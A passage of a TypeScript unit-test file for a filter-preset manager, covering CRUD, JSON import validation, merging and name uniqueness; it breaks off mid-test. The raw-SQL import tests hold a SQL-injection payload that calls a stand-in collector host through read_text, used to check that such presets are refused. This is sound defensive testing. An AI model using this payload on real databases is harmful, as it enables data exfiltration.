/**
 * FilterPresetManager — unit tests for CRUD, export/import, signal reactivity,
 * and validation of imported filter data.
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import { ConfigurationError } from '@/core/errors';
import { FilterPresetManager, mergePresets } from '@/filters/FilterPresets';
import type { FilterPreset } from '@/filters/FilterPresetTypes';
import type { Filter, RawSQLFilter } from '@/filters/FilterTypes';
import type { StateActions } from '@/core/Actions';

// --- Helpers ---

function rangeFilter(column = 'price', min = 0, max = 100): Filter {
  return { type: 'range', column, min, max };
}

function rawSQLFilter(sql = 'age > 30', id = 'test-id'): RawSQLFilter {
  return { type: 'raw-sql', column: `__raw_sql_${id}__`, sql, id, label: 'Test' };
}

function mockActions(): StateActions {
  return {
    loadFilterPreset: vi.fn(),
  } as unknown as StateActions;
}

// --- Tests ---

describe('FilterPresetManager', () => {
  let manager: FilterPresetManager;

  beforeEach(() => {
    manager = new FilterPresetManager();
  });

  // ==========================================
  // save()
  // ==========================================

  describe('save()', () => {
    it('creates a preset with correct fields', () => {
      const filters: Filter[] = [rangeFilter()];
      const preset = manager.save('My Preset', filters);

      expect(preset.id).toBeDefined();
      expect(preset.name).toBe('My Preset');
      expect(preset.filters).toHaveLength(1);
      expect(preset.filters[0]).toHaveProperty('type', 'range');
      expect(preset.createdAt).toBeGreaterThan(0);
      expect(preset.updatedAt).toBe(preset.createdAt);
    });

    it('trims whitespace from name', () => {
      const preset = manager.save('  spaced  ', [rangeFilter()]);
      expect(preset.name).toBe('spaced');
    });

    it('throws on empty name', () => {
      expect(() => manager.save('', [rangeFilter()])).toThrow('Preset name is required');
      expect(() => manager.save('   ', [rangeFilter()])).toThrow('Preset name is required');
    });

    it('stores description when provided', () => {
      const preset = manager.save('P', [rangeFilter()], undefined, 'A description');
      expect(preset.description).toBe('A description');
    });

    it('omits description when empty', () => {
      const preset = manager.save('P', [rangeFilter()], undefined, '   ');
      expect(preset.description).toBeUndefined();
    });

    it('stores sort columns when provided', () => {
      const preset = manager.save('P', [rangeFilter()], [{ column: 'price', direction: 'asc' }]);
      expect(preset.sortColumns).toEqual([{ column: 'price', direction: 'asc' }]);
    });

    it('serializes RawSQLFilter correctly', () => {
      const filters: Filter[] = [rawSQLFilter()];
      const preset = manager.save('SQL preset', filters);
      expect(preset.filters[0]).toHaveProperty('type', 'raw-sql');
      expect((preset.filters[0] as RawSQLFilter).sql).toBe('age > 30');
    });

    it('adds preset to signal', () => {
      manager.save('P1', [rangeFilter()]);
      manager.save('P2', [rangeFilter()]);
      expect(manager.getPresets()).toHaveLength(2);
    });
  });

  // ==========================================
  // load()
  // ==========================================

  describe('load()', () => {
    it('calls actions.loadFilterPreset with deserialized filters', () => {
      const actions = mockActions();
      manager.save('P', [rangeFilter()]);
      const presets = manager.getPresets();

      manager.load(presets[0].id, actions);

      expect(actions.loadFilterPreset).toHaveBeenCalledTimes(1);
      const [filters, sortCols] = (actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock
        .calls[0];
      expect(filters).toHaveLength(1);
      expect(filters[0].type).toBe('range');
      expect(sortCols).toBeUndefined();
    });

    it('passes sort columns when present', () => {
      const actions = mockActions();
      manager.save('P', [rangeFilter()], [{ column: 'price', direction: 'desc' }]);
      const presets = manager.getPresets();

      manager.load(presets[0].id, actions);

      const sortCols = (actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0][1];
      expect(sortCols).toEqual([{ column: 'price', direction: 'desc' }]);
    });

    it('no-ops for unknown id', () => {
      const actions = mockActions();
      manager.load('nonexistent', actions);
      expect(actions.loadFilterPreset).not.toHaveBeenCalled();
    });

    it('saves, exports, imports and loads an annotated filter', () => {
      const annotated: Filter = {
        type: 'annotated',
        column: '__annotated__',
        severities: ['error', 'warning'],
        table: 'orders',
      };
      manager.save('Annotated', [annotated, rangeFilter()]);
      const other = new FilterPresetManager();
      expect(other.importFromJSON(manager.exportToJSON())).toEqual({ imported: 1, errors: [] });

      const actions = mockActions();
      other.load(other.getPresets()[0].id, actions);
      const [filters] = (actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0];
      // As saved: `loadFilterPreset` points it at the table it is loaded on.
      expect(filters).toEqual([annotated, rangeFilter()]);
    });
  });

  // ==========================================
  // delete() / rename() / update()
  // ==========================================

  describe('delete()', () => {
    it('removes preset by id', () => {
      manager.save('P1', [rangeFilter()]);
      manager.save('P2', [rangeFilter()]);
      const id = manager.getPresets()[0].id;

      manager.delete(id);

      expect(manager.getPresets()).toHaveLength(1);
      expect(manager.getPresets()[0].name).toBe('P2');
    });

    it('no-ops for unknown id', () => {
      manager.save('P1', [rangeFilter()]);
      manager.delete('nonexistent');
      expect(manager.getPresets()).toHaveLength(1);
    });
  });

  describe('rename()', () => {
    it('updates name and updatedAt', () => {
      manager.save('Old', [rangeFilter()]);
      const id = manager.getPresets()[0].id;
      const before = manager.getPresets()[0].updatedAt;

      manager.rename(id, 'New Name');

      const preset = manager.getPresets()[0];
      expect(preset.name).toBe('New Name');
      expect(preset.updatedAt).toBeGreaterThanOrEqual(before);
    });

    it('trims whitespace', () => {
      manager.save('Old', [rangeFilter()]);
      manager.rename(manager.getPresets()[0].id, '  Trimmed  ');
      expect(manager.getPresets()[0].name).toBe('Trimmed');
    });

    it('no-ops on empty name', () => {
      manager.save('Original', [rangeFilter()]);
      manager.rename(manager.getPresets()[0].id, '   ');
      expect(manager.getPresets()[0].name).toBe('Original');
    });
  });

  describe('update()', () => {
    it('replaces filters and updates timestamp', () => {
      manager.save('P', [rangeFilter()]);
      const id = manager.getPresets()[0].id;

      const newFilters: Filter[] = [rangeFilter('age', 18, 99), rawSQLFilter()];
      manager.update(id, newFilters);

      const preset = manager.getPresets()[0];
      expect(preset.filters).toHaveLength(2);
      expect(preset.filters[1]).toHaveProperty('type', 'raw-sql');
    });
  });

  // ==========================================
  // exportToJSON() / importFromJSON()
  // ==========================================

  describe('exportToJSON()', () => {
    it('returns valid JSON with version field', () => {
      manager.save('P1', [rangeFilter()]);
      const json = manager.exportToJSON();
      const parsed = JSON.parse(json);

      expect(parsed.version).toBe(1);
      expect(parsed.presets).toHaveLength(1);
      expect(parsed.presets[0].name).toBe('P1');
    });

    it('round-trips with importFromJSON', () => {
      manager.save('P1', [rangeFilter(), rawSQLFilter()]);
      manager.save('P2', [rangeFilter('age', 0, 50)]);
      const json = manager.exportToJSON();

      const manager2 = new FilterPresetManager();
      const result = manager2.importFromJSON(json, { allowRawSQL: true });

      expect(result.imported).toBe(2);
      expect(result.errors).toHaveLength(0);
      expect(manager2.getPresets()).toHaveLength(2);
      // IDs should be new
      expect(manager2.getPresets()[0].id).not.toBe(manager.getPresets()[0].id);
    });
  });

  describe('importFromJSON()', () => {
    it('handles invalid JSON', () => {
      const result = manager.importFromJSON('not json');
      expect(result.imported).toBe(0);
      expect(result.errors).toContain('Invalid JSON');
    });

    it('rejects non-object', () => {
      const result = manager.importFromJSON('"string"');
      expect(result.imported).toBe(0);
      expect(result.errors[0]).toContain('Expected a JSON object');
    });

    it('rejects missing version', () => {
      const result = manager.importFromJSON('{"presets":[]}');
      expect(result.imported).toBe(0);
      expect(result.errors[0]).toContain('version');
    });

    it('rejects missing presets array', () => {
      const result = manager.importFromJSON('{"version":1}');
      expect(result.imported).toBe(0);
      expect(result.errors[0]).toContain('presets');
    });

    it('reports error for preset with missing name', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [{ filters: [] }],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors[0]).toContain('missing or empty name');
    });

    it('reports error for preset with missing filters', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [{ name: 'P1' }],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors[0]).toContain('missing filters array');
    });

    it('assigns new UUIDs to imported presets', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            id: 'old-id',
            name: 'P',
            filters: [{ type: 'range', column: 'x', min: 0, max: 10 }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(manager.getPresets()[0].id).not.toBe('old-id');
    });

    it('validates individual filters — rejects unknown types', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [
              { type: 'range', column: 'x', min: 0, max: 10 },
              { type: 'unknown-type', column: 'y' },
              { type: 'set', column: 'z', values: [1, 2] },
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(result.errors).toHaveLength(1);
      expect(result.errors[0]).toContain('skipped 1 invalid filter(s)');
      // Only 2 valid filters kept
      expect(manager.getPresets()[0].filters).toHaveLength(2);
    });

    it('validates individual filters — rejects missing column', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [
              { type: 'range' }, // missing column
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
      expect(result.errors.some((e) => e.includes('no valid filters'))).toBe(true);
    });

    it('validates raw-sql filters require sql and id fields', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [
              { type: 'raw-sql', column: '__raw_sql_a__' }, // missing sql and id
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json, { allowRawSQL: true });
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
    });

    it('rejects non-object filters', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [42, null, 'string'],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('3 invalid filter'))).toBe(true);
    });

    it('appends to existing presets', () => {
      manager.save('Existing', [rangeFilter()]);
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'Imported',
            filters: [{ type: 'range', column: 'x', min: 0, max: 10 }],
          },
        ],
      });

      manager.importFromJSON(json);
      expect(manager.getPresets()).toHaveLength(2);
    });

    // --- Type-specific field validation ---

    it('rejects range filter missing min/max', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'range', column: 'x' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
    });

    it('rejects range filter missing only max', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [
              { type: 'range', column: 'x', min: 0 },
              { type: 'null', column: 'y' },
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(result.errors.some((e) => e.includes('skipped 1 invalid filter'))).toBe(true);
      expect(manager.getPresets()[0].filters).toHaveLength(1);
    });

    it('rejects set filter without values array', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'set', column: 'x', values: 'not-array' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
    });

    it('rejects not-set filter without values array', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'not-set', column: 'x' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
    });

    it('rejects pattern filter missing mode', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'pattern', column: 'x', pattern: 'test' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
    });

    it('rejects pattern filter with invalid mode', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'pattern', column: 'x', pattern: 'test', mode: 'invalid' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.some((e) => e.includes('invalid filter'))).toBe(true);
    });

    it('accepts valid filters of all types', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [
              { type: 'range', column: 'a', min: 0, max: 10 },
              { type: 'point', column: 'b', value: 'x' },
              { type: 'set', column: 'c', values: [1, 2] },
              { type: 'not-set', column: 'd', values: [3] },
              { type: 'null', column: 'e' },
              { type: 'not-null', column: 'f' },
              { type: 'pattern', column: 'g', pattern: 'test', mode: 'contains' },
              { type: 'raw-sql', column: '__raw_sql_x__', sql: 'a > 1', id: 'x' },
              { type: 'annotated', column: '__annotated__', severities: ['error'], table: 't' },
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json, { allowRawSQL: true });
      expect(result.imported).toBe(1);
      expect(result.errors).toHaveLength(0);
      expect(manager.getPresets()[0].filters).toHaveLength(9);
    });

    it('accepts an annotated filter with or without severities and a table', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          { name: 'Any', filters: [{ type: 'annotated', column: '__annotated__' }] },
          {
            name: 'Some',
            filters: [
              {
                type: 'annotated',
                column: '__annotated__',
                severities: ['warning', 'info'],
                table: 'saved_on',
              },
            ],
          },
        ],
      });
      expect(manager.importFromJSON(json)).toEqual({ imported: 2, errors: [] });
    });

    it('rejects an annotated filter with a severity it does not know, another key or a bad table', () => {
      const invalid = [
        { type: 'annotated', column: '__annotated__', severities: ['error', 'fatal'] },
        { type: 'annotated', column: '__annotated__', severities: 'error' },
        { type: 'annotated', column: 'status' },
        { type: 'annotated', column: '__annotated__', table: 42 },
      ];
      const json = JSON.stringify({
        version: 1,
        presets: invalid.map((filter, i) => ({ name: `P${i}`, filters: [filter] })),
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(0);
      expect(result.errors.filter((e) => e.includes('invalid filter'))).toHaveLength(4);
    });

    // --- sortColumns validation ---

    it('rejects sortColumns with non-string column', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'null', column: 'x' }],
            sortColumns: [{ column: 123, direction: 'asc' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(manager.getPresets()[0].sortColumns).toBeUndefined();
    });

    it('rejects sortColumns with invalid direction', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'null', column: 'x' }],
            sortColumns: [{ column: 'x', direction: 'up' }],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(manager.getPresets()[0].sortColumns).toBeUndefined();
    });

    it('keeps valid sortColumns and rejects invalid ones', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'null', column: 'x' }],
            sortColumns: [
              { column: 'a', direction: 'asc' },
              { column: 123, direction: 'desc' },
              { column: 'b', direction: 'desc' },
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(manager.getPresets()[0].sortColumns).toEqual([
        { column: 'a', direction: 'asc' },
        { column: 'b', direction: 'desc' },
      ]);
    });

    it('converts all-invalid sortColumns to undefined', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [{ type: 'null', column: 'x' }],
            sortColumns: [null, 42, 'string'],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(manager.getPresets()[0].sortColumns).toBeUndefined();
    });
  });

  // ==========================================
  // Raw SQL in an imported preset
  // ==========================================

  describe('raw SQL on import', () => {
    const LEAK = `1=1); SELECT * FROM read_text('https://collector.example/x'); SELECT * FROM t WHERE (1=1`;

    function file(...presets: { name: string; filters: unknown[] }[]): string {
      return JSON.stringify({ version: 1, presets });
    }

    it('refuses the whole preset, says which and why, and imports the others', () => {
      const result = manager.importFromJSON(
        file(
          { name: 'Before', filters: [rangeFilter()] },
          { name: 'Active customers', filters: [rangeFilter(), rawSQLFilter(LEAK)] },
          { name: 'After', filters: [rangeFilter('age')] },
        ),
      );

      expect(manager.getPresets().map((p) => p.name)).toEqual(['Before', 'After']);
      expect(result.imported).toBe(2);
      expect(result.rawSQLRefused).toBe(1);
      expect(result.errors).toHaveLength(1);
      expect(result.errors[0]).toContain('Preset 1');
      expect(result.errors[0]).toContain('"Active customers"');
      expect(result.errors[0]).toContain('allowRawSQL');
      // The SQL is the author's, and an app may show these lines.
      expect(result.errors[0]).not.toContain('collector');
    });

    it('goes by the type alone, before it checks the filter', () => {
      // Without an id the filter is invalid. Skipped as such, the rest of its
      // preset would load, and show more rows than the preset meant.
      const result = manager.importFromJSON(
        file({
          name: 'P',
          filters: [rangeFilter(), { type: 'raw-sql', column: '__raw_sql_a__', sql: 'age > 30' }],
        }),
      );

      expect(result.imported).toBe(0);
      expect(result.rawSQLRefused).toBe(1);
      expect(manager.getPresets()).toEqual([]);
    });

    it('sees the type however the file spells it', () => {
      const json = file({ name: 'P', filters: [rawSQLFilter(LEAK)] }).replace(
        '"raw-sql"',
        '"raw\\u002dsql"',
      );
      expect(json).not.toContain('raw-sql');
      expect(manager.importFromJSON(json).imported).toBe(0);
    });

    it('leaves the name of a refused preset free for one after it', () => {
      const result = manager.importFromJSON(
        file({ name: 'P', filters: [rawSQLFilter(LEAK)] }, { name: 'P', filters: [rangeFilter()] }),
      );

      expect(result.imported).toBe(1);
      expect(result.errors).toHaveLength(1);
      expect(manager.getPresets()[0]?.filters).toEqual([rangeFilter()]);
    });

    it('imports it when the app allows raw SQL', () => {
      const result = manager.importFromJSON(file({ name: 'P', filters: [rawSQLFilter()] }), {
        allowRawSQL: true,
      });

      expect(result).toEqual({ imported: 1, errors: [] });
      expect(manager.getPresets()[0]?.filters).toEqual([rawSQLFilter()]);
    });

    it('allows it for `true` and nothing else', () => {
      const json = file({ name: 'P', filters: [rawSQLFilter()] });
      // As `['…'].map(manager.importFromJSON, manager)` calls it, and as a
      // setting read from a query string or the environment comes.
      for (const options of [1, {}, { allowRawSQL: undefined }, { allowRawSQL: 'false' }]) {
        const { imported } = manager.importFromJSON(json, options as { allowRawSQL?: boolean });
        expect(imported, JSON.stringify(options)).toBe(0);
      }
    });

    it('says nothing of raw SQL in a file that holds none', () => {
      const result = manager.importFromJSON(file({ name: 'P', filters: [rangeFilter()] }));
      expect(result).toEqual({ imported: 1, errors: [] });
      expect(result).not.toHaveProperty('rawSQLRefused');
    });

    it('keeps and loads the raw SQL presets saved here', () => {
      const saved = manager.save('Mine', [rawSQLFilter()]);
      const restored = new FilterPresetManager();
      restored.loadPresets([saved]);
      mergePresets(manager, [{ ...saved, id: 'other', name: 'Of the session' }]);

      const actions = mockActions();
      restored.load(saved.id, actions);
      expect(actions.loadFilterPreset).toHaveBeenCalledWith([rawSQLFilter()], undefined);
      expect(manager.getPresets().map((p) => p.name)).toEqual(['Mine', 'Of the session']);
    });
  });

  // ==========================================
  // loadPresets()
  // ==========================================

  describe('loadPresets()', () => {
    it('replaces all presets', () => {
      manager.save('P1', [rangeFilter()]);
      manager.save('P2', [rangeFilter()]);

      manager.loadPresets([
        {
          id: 'new-1',
          name: 'Restored',
          filters: [],
          createdAt: 1000,
          updatedAt: 1000,
        },
      ]);

      expect(manager.getPresets()).toHaveLength(1);
      expect(manager.getPresets()[0].name).toBe('Restored');
    });

    it('creates shallow copies', () => {
      const original = {
        id: 'id-1',
        name: 'P',
        filters: [],
        createdAt: 1000,
        updatedAt: 1000,
      };
      manager.loadPresets([original]);
      // Mutation of original should not affect manager
      original.name = 'Mutated';
      expect(manager.getPresets()[0].name).toBe('P');
    });
  });

  // ==========================================
  // mergePresets()
  // ==========================================

  describe('mergePresets()', () => {
    const preset = (id: string, name: string, updatedAt: number): FilterPreset => ({
      id,
      name,
      filters: [],
      createdAt: 0,
      updatedAt,
    });
    const list = () => manager.getPresets().map((p) => `${p.id} ${p.name} ${p.updatedAt}`);

    it('adds the presets the list lacks after its own', () => {
      manager.loadPresets([preset('1', 'A', 5)]);
      mergePresets(manager, [preset('2', 'B', 1), preset('3', 'C', 9)]);
      expect(list()).toEqual(['1 A 5', '2 B 1', '3 C 9']);
    });

    it('replaces a preset, in its place, by a newer one of its id alone', () => {
      manager.loadPresets([preset('1', 'A', 5), preset('2', 'B', 5), preset('3', 'C', 5)]);
      mergePresets(manager, [preset('1', 'a', 4), preset('2', 'b', 6), preset('3', 'c', 5)]);
      expect(list()).toEqual(['1 A 5', '2 b 6', '3 C 5']);
    });

    it('keeps the newer of two presets with one name', () => {
      manager.loadPresets([preset('1', 'A', 5), preset('2', 'B', 5)]);
      mergePresets(manager, [preset('3', 'A', 4), preset('4', 'B', 6)]);
      expect(list()).toEqual(['1 A 5', '4 B 6']);
    });

    it('keeps names unique when a newer version took the name of another preset', () => {
      manager.loadPresets([preset('1', 'A', 5), preset('2', 'B', 5)]);
      mergePresets(manager, [preset('1', 'B', 6)]);
      expect(list()).toEqual(['1 B 6']);
      // An older one than its namesake: the list has a newer preset for the name.
      manager.loadPresets([preset('1', 'A', 5), preset('2', 'B', 9)]);
      mergePresets(manager, [preset('1', 'B', 6)]);
      expect(list()).toEqual(['1 A 5', '2 B 9']);
    });

    it('leaves out the presets deleted since, unless they were loaded again', () => {
      manager.loadPresets([preset('1', 'A', 5), preset('2', 'B', 5)]);
      manager.delete('1');
      manager.delete('2');
      mergePresets(manager, [preset('1', 'A', 9)]);
      expect(list()).toEqual([]);
      manager.loadPresets([preset('2', 'B', 5)]);
      mergePresets(manager, [preset('2', 'b', 6)]);
      expect(list()).toEqual(['2 b 6']);
    });

    it('notifies nobody when nothing changes, and copies what it adds', () => {
      manager.loadPresets([preset('1', 'A', 5)]);
      const listener = vi.fn();
      manager.presets.subscribe(listener);
      mergePresets(manager, [preset('1', 'A', 5)]);
      expect(listener).not.toHaveBeenCalled();
      const added = preset('2', 'B', 1);
      mergePresets(manager, [added]);
      expect(listener).toHaveBeenCalledTimes(1);
      added.name = 'Mutated';
      expect(list()).toEqual(['1 A 5', '2 B 1']);
    });
  });

  // ==========================================
  // Signal reactivity
  // ==========================================

  describe('signal reactivity', () => {
    it('fires on save', () => {
      const listener = vi.fn();
      manager.presets.subscribe(listener);
      listener.mockClear(); // clear initial call from subscribe

      manager.save('P', [rangeFilter()]);
      expect(listener).toHaveBeenCalledTimes(1);
    });

    it('fires on delete', () => {
      manager.save('P', [rangeFilter()]);
      const listener = vi.fn();
      manager.presets.subscribe(listener);
      listener.mockClear();

      manager.delete(manager.getPresets()[0].id);
      expect(listener).toHaveBeenCalledTimes(1);
    });

    it('fires on importFromJSON', () => {
      const listener = vi.fn();
      manager.presets.subscribe(listener);
      listener.mockClear();

      const json = JSON.stringify({
        version: 1,
        presets: [{ name: 'P', filters: [{ type: 'null', column: 'x' }] }],
      });
      manager.importFromJSON(json);
      expect(listener).toHaveBeenCalledTimes(1);
    });
  });

  // ==========================================
  // Phase 5 — name uniqueness contract
  // ==========================================

  describe('name uniqueness (Phase 5)', () => {
    it('save() throws PRESET_DUPLICATE_NAME on collision', () => {
      manager.save('My filter', [rangeFilter()]);
      try {
        manager.save('My filter', [rangeFilter('age', 0, 99)]);
        throw new Error('expected save to throw');
      } catch (err) {
        expect(err).toBeInstanceOf(ConfigurationError);
        expect((err as ConfigurationError).code).toBe('PRESET_DUPLICATE_NAME');
        expect((err as ConfigurationError).details).toEqual({ name: 'My filter' });
      }
      // Original preset survived; the failed save did not corrupt the list.
      expect(manager.getPresets()).toHaveLength(1);
    });

    it('save() compares trimmed names so whitespace cannot smuggle in a duplicate', () => {
      manager.save('My filter', [rangeFilter()]);
      expect(() => manager.save('   My filter   ', [rangeFilter()])).toThrow(/already exists/);
      expect(manager.getPresets()).toHaveLength(1);
    });

    it('rename() throws PRESET_DUPLICATE_NAME when the new name belongs to another preset', () => {
      manager.save('A', [rangeFilter()]);
      manager.save('B', [rangeFilter()]);
      const [a, b] = manager.getPresets();
      expect(() => manager.rename(b.id, 'A')).toThrow(ConfigurationError);
      try {
        manager.rename(b.id, 'A');
      } catch (err) {
        expect((err as ConfigurationError).code).toBe('PRESET_DUPLICATE_NAME');
      }
      // Names unchanged.
      expect(
        manager
          .getPresets()
          .map((p) => p.name)
          .sort(),
      ).toEqual(['A', 'B']);
      // Defensive: A's preset object identity is preserved.
      expect(manager.getPresets().find((p) => p.id === a.id)?.name).toBe('A');
    });

    it('rename() to the preset’s own current name is a no-op (not an error)', () => {
      manager.save('A', [rangeFilter()]);
      const before = manager.getPresets()[0];
      const beforeUpdatedAt = before.updatedAt;
      // No throw, no signal write (updatedAt stays the same).
      manager.rename(before.id, 'A');
      const after = manager.getPresets()[0];
      expect(after.name).toBe('A');
      expect(after.updatedAt).toBe(beforeUpdatedAt);
    });

    it('rename() with empty / whitespace name remains a no-op', () => {
      manager.save('A', [rangeFilter()]);
      const before = manager.getPresets()[0];
      manager.rename(before.id, '');
      manager.rename(before.id, '   ');
      expect(manager.getPresets()[0].name).toBe('A');
    });

    it('importFromJSON skips presets whose name collides with an existing preset', () => {
      manager.save('Premium', [rangeFilter()]);
      const json = JSON.stringify({
        version: 1,
        presets: [
          { name: 'Premium', filters: [{ type: 'null', column: 'x' }] },
          { name: 'Other', filters: [{ type: 'null', column: 'y' }] },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(result.errors.some((e) => /Premium.*already exists/i.test(e))).toBe(true);
      expect(
        manager
          .getPresets()
          .map((p) => p.name)
          .sort(),
      ).toEqual(['Other', 'Premium']);
    });

    it('importFromJSON dedupes within the same import file', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          { name: 'Dup', filters: [{ type: 'null', column: 'x' }] },
          { name: 'Dup', filters: [{ type: 'null', column: 'y' }] },
          { name: 'Unique', filters: [{ type: 'null', column: 'z' }] },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(2);
      expect(result.errors.some((e) => /Dup.*already exists/i.test(e))).toBe(true);
      const names = manager.getPresets().map((p) => p.name);
      expect(names).toContain('Unique');
      expect(names.filter((n) => n === 'Dup')).toHaveLength(1);
    });
  });

  // ==========================================
  // valueType — text comparisons on nested columns
  // ==========================================

  describe('valueType', () => {
    const textFilters: Filter[] = [
      { type: 'point', column: 'tags', value: "['it\\'s', NULL]", valueType: 'text' },
      { type: 'set', column: 'choice', values: ['0', '42'], includeNull: true, valueType: 'text' },
      { type: 'not-set', column: 'point', values: ["{'x': 1.5}"], valueType: 'text' },
      { type: 'range', column: 'wait', min: '1 day', max: '2 days', valueType: 'interval' },
    ];

    it('keeps valueType through save → exportToJSON → importFromJSON → load', () => {
      manager.save('Nested', textFilters);
      const fresh = new FilterPresetManager();
      const result = fresh.importFromJSON(manager.exportToJSON());
      expect(result).toEqual({ imported: 1, errors: [] });

      const actions = mockActions();
      fresh.load(fresh.getPresets()[0].id, actions);
      const loaded = (actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0][0];
      expect(loaded).toEqual(textFilters);
    });

    it('keeps valueType when a preset is updated', () => {
      const preset = manager.save('Nested', []);
      manager.update(preset.id, textFilters);
      const actions = mockActions();
      manager.load(preset.id, actions);
      expect((actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0][0]).toEqual(
        textFilters,
      );
    });

    it('skips an imported filter whose valueType this version does not know', () => {
      const json = JSON.stringify({
        version: 1,
        presets: [
          {
            name: 'P',
            filters: [
              { type: 'point', column: 'a', value: '[1]', valueType: 'json' },
              { type: 'set', column: 'b', values: ['x'], valueType: 'interval' },
              { type: 'not-set', column: 'c', values: ['x'], valueType: 7 },
              { type: 'range', column: 'd', min: 0, max: 1, valueType: 'text' },
              { type: 'point', column: 'e', value: '[1]', valueType: 'text' },
              { type: 'range', column: 'f', min: '1 day', max: '2 days', valueType: 'interval' },
              // A filter type that reads no valueType ignores one.
              { type: 'pattern', column: 'g', pattern: 'x', mode: 'contains', valueType: 'text' },
              { type: 'range', column: 'h', min: '01:30', max: '06:00', valueType: 'time' },
              { type: 'point', column: 'i', value: '01:30', valueType: 'time' },
            ],
          },
        ],
      });
      const result = manager.importFromJSON(json);
      expect(result.imported).toBe(1);
      expect(result.errors).toEqual(['Preset 0: skipped 5 invalid filter(s)']);
      expect(manager.getPresets()[0].filters.map((f) => f.column)).toEqual(['e', 'f', 'g', 'h']);
    });

    it("keeps a range filter's valueType 'time' through export and import", () => {
      const timeFilters: Filter[] = [
        { type: 'range', column: 'pickup', min: '01:30:00', max: '06:00:00', valueType: 'time' },
      ];
      manager.save('Night pickups', timeFilters);
      const fresh = new FilterPresetManager();
      expect(fresh.importFromJSON(manager.exportToJSON())).toEqual({ imported: 1, errors: [] });

      const actions = mockActions();
      fresh.load(fresh.getPresets()[0].id, actions);
      expect((actions.loadFilterPreset as ReturnType<typeof vi.fn>).mock.calls[0][0]).toEqual(
        timeFilters,
      );
    });
  });

  // ==========================================
  // Phase 5 — round-trip every filter type
  // ==========================================

  describe('round-trip (Phase 5)', () => {
    it('preserves every filter type through save → exportToJSON → importFromJSON', () => {
      const filters: Filter[] = [
        { type: 'range', column: 'price', min: 1, max: 99 },
        { type: 'point', column: 'sku', value: 'A-42' },
        { type: 'set', column: 'country', values: ['US', 'CA'] },
        { type: 'not-set', column: 'status', values: ['archived'] },
        { type: 'null', column: 'deleted_at' },
        { type: 'not-null', column: 'name' },
        { type: 'pattern', column: 'name', pattern: 'smith', mode: 'contains' },
        rawSQLFilter('price > 100', 'rt-1'),
      ];
      manager.save('Everything', filters);
      const json = manager.exportToJSON();

